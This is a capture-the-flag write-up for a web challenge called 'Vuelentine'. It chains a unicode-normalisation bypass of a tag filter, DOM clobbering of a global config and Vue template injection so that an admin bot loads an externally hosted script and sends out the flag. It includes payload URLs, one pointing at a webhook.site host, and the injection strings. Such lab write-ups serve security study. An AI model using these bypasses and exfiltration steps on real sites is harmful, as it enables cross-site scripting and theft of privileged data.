## Vuelentine 

steps to solve
- Notice the ThemeLoader.init function reads windows.CardConfig. Realise we can clobber a global scope element like Windows.cardConfig
- we use the /setLetter msg parameter to create this element. `<>` tags are directly blocked. Reading the source code, you realise after converting to base64 and forcing back to ASCII, there is some unicode normalization that can happen which we can exploit. FInd 2 special characters that wrap around and normalize to < and > respectively
- submit `http://localhost:3000/setTestLetter?msg=%C2%BCform%20name%3D%22cardConfig%22%20data-src%3D%22https%3A%2F%2Fwebhook.site%2F75a3737d-1f2b-4dc4-8bd2-54a61af81bbc%22%C2%BE`. (I've put a webhook here, but it should point to a external source with a exploit script)
- First host your payload where you have the exploit to visit /flag endpoint and send the flag. since the admin bot it visiting, it will have the attacked httpOnly cookie, and therefore can fetch data from /flag endpoint (which throws an error unless it is accessed by the admin).
- now put that url into the above payload. It will load and give you a uuid. Save as test letter uuid. 
- now we have a form element with name cardConfig, which automatically become global variable and can be clobbered. This is sitting in the DOM. However it is not loaded yet. 
- so we need a way to specifically call ThemeLoader.init. We do this by using vue tags
- we pass the init function to _s and call it. One way to do this is through the following tags: 
｛｛z=0｝｝,｛｛a=`｝｝,｛｛iiii｝｝,｛｛`[z]｝｝,｛｛a+=`｝｝,｛｛nnnn｝｝',｛｛`[z]｝｝,｛｛a+=`｝｝,｛｛iiii｝｝,｛｛`[z]｝｝,｛｛a+=`｝｝,｛｛tttt｝｝,｛｛`[z]｝｝',｛｛T[a]｝｝'

- to do this btw, {} are blocked (which is what allows you to carry out the java statements), so we just use `｛｛`. 
- now once you have the letter, you can preview it with the letter and the tag uuids, which builds the form element and consequenntly calls it, loading the script.
- so you do `http://localhost:3000/preview.html?card=2fdf743f-dd01-4e6b-a6f3-4b5ef813b513&tags=de1cd16a-504f-46c3-9cbf-fdb411cef49d,8708fe2b-7c9f-41a5-a247-3d6bcfde8ea7... (all 14 tag uuids)` which we send to /sendAdminURL endpoint, making the admin bot review the letter. 
- therefore, the form element finally loads, the admin bot visits the src script which has out malicious payload and because of strict dynamic, runs it; thus fetching the flag.

[Solve script](solve.py)
